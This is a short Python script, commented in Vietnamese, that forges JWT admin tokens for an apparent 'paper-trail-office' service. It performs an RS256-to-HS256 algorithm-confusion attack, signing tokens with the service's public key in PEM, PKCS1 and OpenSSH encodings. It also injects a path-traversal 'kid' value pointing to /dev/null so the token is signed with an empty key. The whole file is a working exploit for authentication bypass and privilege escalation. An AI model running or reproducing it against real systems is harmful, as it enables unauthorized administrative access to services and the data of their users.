import base64
import json
import hmac
import hashlib
import time
from cryptography.hazmat.primitives import serialization
from jwt.algorithms import RSAAlgorithm

# JWK mà bạn đã tìm thấy
jwk_data = {
    "alg": "RS256",
    "e": "AQAB",
    "kid": "front-desk-2026",
    "kty": "RSA",
    "n": "t87mT1U1O0lTpQ9YQ-PtVtzEKEX-hKHBaPaWNfkpxVjuyDhDKaUgoRxslMyKurgny_TvUlPS9f4YtNnlc2W-gwej--PMoS99z5PyCXOtOqYQ5fT5fqrxY1HdD1YCu-hImd7fQEb9OgLs_AaVsofBVsh4VQv4zTff4ugaiSLHZiUEf_Qku8OAC8e6_JXyhfuJRiXeYz6NW6goyk-F35gVuoPIo2JbHqVKp-R27Rf_7uxGJj7L1d72jGCWVFbEves2zPKVQXJrl_mX1G7BVwzini8VtoAD1EZXwCzvHnI6gyZxAjmY_F5RHto76ItAVNA9V3fO-uC3pItw_MWIXc9jPw",
    "use": "sig"
}

public_key_obj = RSAAlgorithm.from_jwk(jwk_data)

# Máy chủ có thể đang dùng 1 trong các chuẩn chuỗi sau làm Secret Key:
secrets = {
    "1. PEM_SPKI (Chuẩn thư viện hiện đại)": public_key_obj.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo
    ),
    "2. PEM_PKCS1 (Chuẩn thư viện cũ)": public_key_obj.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.PKCS1
    ),
    "3. OpenSSH (Chuẩn khóa SSH)": public_key_obj.public_bytes(
        encoding=serialization.Encoding.OpenSSH,
        format=serialization.PublicFormat.OpenSSH
    ),
    "4. Path_Traversal (/dev/null)": b"" # Kịch bản ép server đọc file rỗng
}

def b64url(data):
    if isinstance(data, str): data = data.encode()
    return base64.urlsafe_b64encode(data).replace(b'=', b'')

now = int(time.time())
payload = {
    "iss": "paper-trail-office",
    "aud": "paper-trail-visitors",  # <-- TUYỆT ĐỐI GIỮ NGUYÊN ĐỂ KHÔNG BỊ LỖI AUDIENCE
    "sub": "c3a0d54c9e310849",
    "name": "Alex",
    "role": "admin", # Tạm dùng admin
    "iat": now,
    "nbf": now,
    "exp": now + 3600
}
payload_b64 = b64url(json.dumps(payload, separators=(',', ':')))

print("=== HÃY THỬ LẦN LƯỢT 4 TOKEN DƯỚI ĐÂY ===")

for name, secret in secrets.items():
    header = {"alg": "HS256", "kid": "front-desk-2026", "typ": "JWT"}
    
    # Ép lỗi Path Traversal cho kịch bản số 4
    if "Path_Traversal" in name:
        header["kid"] = "../../../../../../../../../../../../../../../dev/null"
    
    header_b64 = b64url(json.dumps(header, separators=(',', ':')))
    msg = header_b64 + b"." + payload_b64
    sig = b64url(hmac.new(secret, msg, hashlib.sha256).digest())
    token = msg + b"." + sig
    
    print(f"\n[+] {name}:")
    print(token.decode())